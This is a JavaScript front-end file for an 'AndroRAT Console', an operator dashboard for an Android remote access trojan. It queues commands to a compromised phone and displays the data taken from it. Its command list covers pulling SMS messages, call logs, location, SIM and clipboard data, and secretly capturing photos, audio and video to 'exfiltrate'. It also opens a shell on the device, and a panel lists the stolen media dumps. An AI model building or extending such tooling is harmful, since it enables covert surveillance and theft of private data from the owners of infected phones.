/* ================= AndroRAT Console — app logic ================= */
"use strict";

const $ = (sel) => document.querySelector(sel);
const $$ = (sel) => Array.from(document.querySelectorAll(sel));

const state = {
  token: new URLSearchParams(location.search).get("token") || "",
  level: "",
  dumpType: "",
  connected: false,
  counts: { commands: 0, messages: 0, errors: 0, dumps: 0 },
  history: { commands: [], messages: [], errors: [], dumps: [] },
};

function api(path, opts) {
  const headers = Object.assign({ "Content-Type": "application/json" }, (opts || {}).headers || {});
  if (state.token) headers["Authorization"] = "Bearer " + state.token;
  return fetch(path + (state.token && path.startsWith("/api") ? (path.includes("?") ? "&" : "?") + "token=" + encodeURIComponent(state.token) : ""), Object.assign({}, opts, { headers }))
    .then(async (r) => {
      const data = await r.json().catch(() => ({}));
      if (!r.ok) throw new Error(data.error || ("HTTP " + r.status));
      return data;
    });
}

function h(tag, attrs, children) {
  const el = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs || {})) {
    if (k === "class") el.className = v;
    else if (k === "text") el.textContent = v;
    else if (k.startsWith("on")) el.addEventListener(k.slice(2), v);
    else el.setAttribute(k, v);
  }
  for (const child of children || []) el.appendChild(child);
  return el;
}

function fmtTime(ts) {
  if (!ts) return "—";
  return new Date(ts * 1000).toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", second: "2-digit" });
}
function fmtAgo(ts) {
  if (!ts) return "—";
  const s = Math.max(0, (Date.now() / 1000) - ts);
  if (s < 5) return "just now";
  if (s < 60) return Math.floor(s) + "s ago";
  if (s < 3600) return Math.floor(s / 60) + "m ago";
  return Math.floor(s / 3600) + "h ago";
}
function fmtBytes(n) {
  if (n < 1024) return n + " B";
  if (n < 1048576) return (n / 1024).toFixed(1) + " KB";
  return (n / 1048576).toFixed(1) + " MB";
}

function toast(message, kind) {
  const wrap = $("#toasts");
  const el = h("div", { class: "toast " + (kind === "err" ? "toast-err" : "toast-ok") }, [
    h("span", { text: kind === "err" ? "✕" : "✓" }),
    h("span", { text: message }),
  ]);
  wrap.appendChild(el);
  setTimeout(() => { el.classList.add("out"); setTimeout(() => el.remove(), 400); }, 3200);
}

/* ---------------- tabs ---------------- */
$$("#tabs .tab").forEach((tab) => {
  tab.addEventListener("click", () => {
    $$("#tabs .tab").forEach((t) => t.classList.remove("active"));
    $$(".panel").forEach((p) => p.classList.remove("active"));
    tab.classList.add("active");
    $("#panel-" + tab.dataset.tab).classList.add("active");
    if (tab.dataset.tab === "logs") refreshLogs();
    if (tab.dataset.tab === "errors") refreshErrors();
    if (tab.dataset.tab === "dumps") refreshDumps();
  });
});

/* ---------------- quick commands ---------------- */
const COMMANDS = [
  ["deviceInfo", "manufacturer, model, Android release"],
  ["getSMS inbox", "pull the SMS inbox to a dump file"],
  ["getSMS sent", "pull the sent SMS box"],
  ["getCallLogs", "call history into a dump file"],
  ["getLocation", "GPS / network coordinates"],
  ["getIP", "device IP address"],
  ["getSimDetails", "SIM / subscription details"],
  ["getClipData", "current clipboard text"],
  ["getMACAddress", "device MAC address"],
  ["camList", "list camera IDs"],
  ["takepic 0", "capture a photo (camera 0)"],
  ["takepic 1", "capture a photo (front camera)"],
  ["startAudio", "start the audio recording service"],
  ["stopAudio", "stop recording and exfiltrate"],
  ["startVideo 0", "start the video recorder"],
  ["stopVideo", "stop recording and exfiltrate"],
  ["screenshot", "screen capture (OS consent prompt on-device)"],
  ["vibrate 3", "buzz the device 3 times"],
  ["shell", "open the interactive device shell"],
  ["clear", "reset the device-side banner"],
  ["exit", "close the session (device reconnects)"],
];

function buildCmdGrid() {
  const grid = $("#cmdGrid");
  grid.innerHTML = "";
  for (const [cmd, desc] of COMMANDS) {
    grid.appendChild(h("button", {
      class: "cmd-item", onclick: () => sendCommand(cmd),
    }, [
      h("span", { class: "cmd-name", text: cmd }),
      h("span", { class: "cmd-desc", text: desc }),
    ]));
  }
}

function sendCommand(cmd) {
  api("/api/command", { method: "POST", body: JSON.stringify({ command: cmd }) })
    .then(() => toast("queued: " + cmd))
    .catch((e) => toast(e.message, "err"));
}

$("#cmdSend").addEventListener("click", () => {
  const input = $("#cmdInput");
  const cmd = input.value.trim();
  if (!cmd) return;
  sendCommand(cmd);
  input.value = "";
});
$("#cmdInput").addEventListener("keydown", (e) => {
  if (e.key === "Enter") $("#cmdSend").click();
});
$$(".mini-chip").forEach((chip) =>
  chip.addEventListener("click", () => sendCommand(chip.dataset.cmd)));

document.addEventListener("keydown", (e) => {
  if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === "k") {
    e.preventDefault();
    $$("#tabs .tab").forEach((t) => t.classList.remove("active"));
    $$(".panel").forEach((p) => p.classList.remove("active"));
    $('#tabs .tab[data-tab="terminal"]').classList.add("active");
    $("#panel-terminal").classList.add("active");
    $("#cmdInput").focus();
  }
});

/* ---------------- streams (terminal + overview) ---------------- */
const SOURCE_LABELS = {
  device: "device", console: "console", session: "session",
  web: "console", server: "server", build: "build",
};

function eventLine(ev, withSource) {
  const line = h("div", { class: "stream-line" });
  line.appendChild(h("span", { class: "ts", text: fmtTime(ev.ts) }));
  if (withSource) {
    line.appendChild(h("span", {
      class: "src-tag src-" + (SOURCE_LABELS[ev.source] ? ev.source : "server"),
      text: ev.source,
    }));
  }
  const cls = ev.level === "error" ? "msg-error" : ev.level === "warn" ? "msg-warn"
    : ev.level === "debug" ? "msg-debug" : "msg-info";
  line.appendChild(h("span", { class: cls, text: ev.message }));
  return line;
}

function pushEvent(ev) {
  state.counts.messages += (ev.source === "device") ? 1 : 0;
  if (ev.level === "error") state.counts.errors += 1;
  if (ev.source === "console" && ev.message.startsWith("command")) state.counts.commands += 1;

  for (const [id, limit] of [["#overviewStream", 120], ["#terminal", 400]]) {
    const box = $(id);
    if (!box) continue;
    const empty = box.querySelector(".term-empty");
    if (empty) empty.remove();
    const atBottom = box.scrollHeight - box.scrollTop - box.clientHeight < 60;
    box.appendChild(eventLine(ev, id === "#terminal" ? true : true));
    while (box.children.length > limit) box.removeChild(box.firstChild);
    if (atBottom) box.scrollTop = box.scrollHeight;
  }
  bumpHistory(ev);
  renderStats();
}

function bumpHistory(ev) {
  const bucket = Math.floor(Date.now() / 60000);
  const map = { commands: "commands", messages: "messages", errors: "errors" };
  let key = null;
  if (ev.level === "error" || ev.level === "warn") key = "errors";
  else if (ev.source === "console" && ev.message.startsWith("command")) key = "commands";
  else key = "messages";
  const hist = state.history[key];
  const last = hist[hist.length - 1];
  if (last && last.bucket === bucket) last.n += 1;
  else hist.push({ bucket, n: 1 });
  while (hist.length > 60) hist.shift();
}

function drawSparkline(svgId, series) {
  const svg = $(svgId);
  if (!svg) return;
  const data = series.slice(-30).map((p) => p.n);
  while (data.length < 30) data.unshift(0);
  const max = Math.max(4, ...data);
  const pts = data.map((n, i) => {
    const x = (i / (data.length - 1)) * 100;
    const y = 26 - (n / max) * 22;
    return x.toFixed(1) + "," + y.toFixed(1);
  });
  svg.innerHTML =
    '<polygon points="0,28 ' + pts.join(" ") + ' 100,28"></polygon>' +
    '<polyline points="' + pts.join(" ") + '"></polyline>';
}

function renderStats() {
  $("#statCommands").textContent = state.counts.commands;
  $("#statMessages").textContent = state.counts.messages;
  $("#statErrors").textContent = state.counts.errors;
  $("#statDumps").textContent = state.counts.dumps;
  drawSparkline("#sparkCommands", state.history.commands);
  drawSparkline("#sparkMessages", state.history.messages);
  drawSparkline("#sparkErrors", state.history.errors);
  drawSparkline("#sparkDumps", state.history.dumps);
}

function renderFlow() {
  const svg = $("#flowChart");
  if (!svg) return;
  const series = state.history.messages.slice(-24);
  const max = Math.max(2, ...series.map((p) => p.n));
  const w = 320 / 24;
  let html = '<defs><linearGradient id="gradBar" x1="0" y1="0" x2="0" y2="1">' +
    '<stop offset="0" stop-color="#6366f1"/><stop offset="1" stop-color="#22d3ee"/>' +
    "</linearGradient></defs>";
  for (let i = 0; i < 24; i++) {
    const n = series[i] ? series[i].n : 0;
    const bh = Math.max(3, (n / max) * 74);
    html += '<rect class="bar" x="' + (i * w + 3) + '" y="' + (82 - bh) + '" width="' +
      (w - 6) + '" height="' + bh + '" rx="3"></rect>';
  }
  svg.innerHTML = html;
}

/* ---------------- state polling ---------------- */
function applyState(s) {
  state.connected = s.connected;
  state.counts.commands = s.counts.commands;
  state.counts.messages = s.counts.messages;
  state.counts.errors = s.counts.errors;
  state.counts.dumps = s.counts.dumps;

  const pill = $("#connPill");
  pill.classList.toggle("is-off", !s.connected);
  $("#connText").textContent = s.connected ? "device connected" : "listening";
  $("#protoChip").textContent = "proto " + (s.protocol || "—");
  $("#modelChip").textContent = s.model ? s.model.slice(0, 26) : "device —";
  $("#rowListener").textContent = s.listener || "—";
  $("#rowPeer").textContent = s.peer || "—";
  $("#rowProto").textContent = s.protocol || "—";
  $("#rowModel").textContent = s.model || "—";
  $("#rowConnectedAt").textContent = s.connected_at ? fmtTime(s.connected_at) : "—";
  $("#rowLastAct").textContent = s.last_activity ? fmtAgo(s.last_activity) : "—";
  $("#rowTunnel").textContent = s.tunnel ? (s.tunnel.host + ":" + s.tunnel.port + " (" + s.tunnel.provider + ")") : "direct";
  $("#sessionHint").textContent = s.connected ? ("connected " + fmtAgo(s.connected_at)) : "no device yet";

  const up = s.connected && s.connected_at ? Math.floor(s.now - s.connected_at) : 0;
  const hh = String(Math.floor(up / 3600)).padStart(2, "0");
  const mm = String(Math.floor((up % 3600) / 60)).padStart(2, "0");
  const ss = String(up % 60).padStart(2, "0");
  $("#uptimeChip").textContent = hh + ":" + mm + ":" + ss;
  renderStats();
  renderFlow();
}

function refreshState() {
  api("/api/state").then((d) => applyState(d.state)).catch(() => {});
}

/* ---------------- logs panel ---------------- */
function refreshLogs() {
  const q = $("#logSearch").value.trim();
  let url = "/api/logs?limit=300";
  if (state.level) url += "&level=" + state.level;
  if (q) url += "&q=" + encodeURIComponent(q);
  api(url).then((d) => {
    const table = $("#logTable");
    table.innerHTML = "";
    if (!d.events.length) {
      table.appendChild(h("div", { class: "empty-state" }, [
        h("strong", { text: "No log entries" }),
        h("span", { text: "run a command — every session event lands here" }),
      ]));
      return;
    }
    for (const ev of d.events.slice().reverse()) {
      table.appendChild(h("div", { class: "log-row" }, [
        h("span", { class: "log-time", text: fmtTime(ev.ts) }),
        h("span", { class: "log-level level-" + ev.level, text: ev.level }),
        h("span", { class: "log-source", text: ev.source }),
        h("span", { class: "log-msg", text: ev.message }),
      ]));
    }
  }).catch((e) => toast(e.message, "err"));
}

$$("#logLevelSeg .seg-btn").forEach((btn) => btn.addEventListener("click", () => {
  $$("#logLevelSeg .seg-btn").forEach((b) => b.classList.remove("active"));
  btn.classList.add("active");
  state.level = btn.dataset.level;
  refreshLogs();
}));
$("#logSearch").addEventListener("input", () => {
  clearTimeout(window._logT);
  window._logT = setTimeout(refreshLogs, 250);
});
$("#logRefresh").addEventListener("click", refreshLogs);
$("#logClear").addEventListener("click", () => {
  api("/api/logs/clear", { method: "POST", body: "{}" })
    .then(() => { toast("log buffer cleared"); refreshLogs(); })
    .catch((e) => toast(e.message, "err"));
});
$("#logExport").addEventListener("click", () => {
  window.open("/api/logs/export" + (state.token ? "?token=" + encodeURIComponent(state.token) : ""), "_blank");
});
$("#termExport").addEventListener("click", () => {
  window.open("/api/logs/export" + (state.token ? "?token=" + encodeURIComponent(state.token) : ""), "_blank");
});
$("#termClear").addEventListener("click", () => {
  const box = $("#terminal");
  box.innerHTML = "";
});

/* ---------------- errors panel ---------------- */
function refreshErrors() {
  api("/api/errors").then((d) => {
    const list = $("#errList");
    list.innerHTML = "";
    if (!d.errors.length) {
      list.appendChild(h("div", { class: "empty-state" }, [
        h("strong", { text: "All clear" }),
        h("span", { text: "no warnings or errors recorded in this session" }),
      ]));
      return;
    }
    for (const err of d.errors) {
      list.appendChild(h("div", { class: "err-item level-" + err.level }, [
        h("div", { class: "err-top" }, [
          h("div", { class: "err-msg", text: err.message }),
          h("div", { class: "err-count", text: String(err.count) }),
        ]),
        h("div", { class: "err-meta" }, [
          h("span", { text: "source: " + err.source }),
          h("span", { text: "first " + fmtAgo(err.first) }),
          h("span", { text: "last " + fmtAgo(err.last) }),
        ]),
      ]));
    }
  }).catch((e) => toast(e.message, "err"));
}

/* ---------------- dumps panel ---------------- */
function refreshDumps() {
  api("/api/dumps").then((d) => {
    const grid = $("#dumpGrid");
    grid.innerHTML = "";
    const items = d.dumps.filter((f) => !state.dumpType || f.type === state.dumpType);
    if (!items.length) {
      grid.appendChild(h("div", { class: "empty-state" }, [
        h("strong", { text: "No dumps yet" }),
        h("span", { text: "pictures, audio, video and text dumps appear here" }),
      ]));
      return;
    }
    for (const file of items) grid.appendChild(dumpCard(file));
  }).catch((e) => toast(e.message, "err"));
}

function dumpCard(file) {
  const url = file.url + (state.token ? "?token=" + encodeURIComponent(state.token) : "");
  const wrap = h("div", { class: "dump-preview-wrap" });
  const box = h("div", { class: "dump-preview" });
  if (file.type === "image") {
    box.appendChild(h("img", { src: url, alt: file.name, loading: "lazy" }));
  } else if (file.type === "video") {
    const v = h("video", { src: url, controls: "controls", preload: "metadata" });
    box.appendChild(v);
  } else if (file.type === "audio") {
    box.appendChild(h("audio", { src: url, controls: "controls", preload: "metadata" }));
  } else {
    box.appendChild(h("div", { class: "ph" }, [
      h("svg", { viewBox: "0 0 24 24" }, []),
      h("span", { text: file.type }),
    ]));
  }
  wrap.appendChild(box);
  wrap.appendChild(h("div", { class: "dump-type", text: file.type }));
  return h("div", { class: "dump-card" }, [
    wrap,
    h("div", { class: "dump-body" }, [
      h("div", { class: "dump-name", text: file.name }),
      h("div", { class: "dump-meta", text: fmtBytes(file.size) + " · " + fmtAgo(file.mtime) }),
      h("div", { class: "dump-actions" }, [
        h("button", {
          class: "btn btn-ghost btn-sm", text: "download",
          onclick: () => window.open(url, "_blank"),
        }),
      ]),
    ]),
  ]);
}

$$("#dumpFilter .seg-btn").forEach((btn) => btn.addEventListener("click", () => {
  $$("#dumpFilter .seg-btn").forEach((b) => b.classList.remove("active"));
  btn.classList.add("active");
  state.dumpType = btn.dataset.type;
  refreshDumps();
}));
$("#dumpRefresh").addEventListener("click", refreshDumps);

/* ---------------- SSE live stream ---------------- */
function connectSSE() {
  const es = new EventSource("/api/stream" + (state.token ? "?token=" + encodeURIComponent(state.token) : ""));
  es.onmessage = (msg) => {
    let data;
    try { data = JSON.parse(msg.data); } catch { return; }
    if (data.hello && data.state) { applyState(data.state); return; }
    if (data.ping) return;
    if (data.event) pushEvent(data.event);
  };
  es.onerror = () => {
    es.close();
    setTimeout(connectSSE, 3000);
  };
}

/* ---------------- clock + boot ---------------- */
setInterval(() => {
  $("#footClock").textContent = new Date().toLocaleString();
  if (state.connected) refreshState();
}, 1000);

buildCmdGrid();
refreshState();
refreshLogs();
refreshErrors();
refreshDumps();
connectSSE();
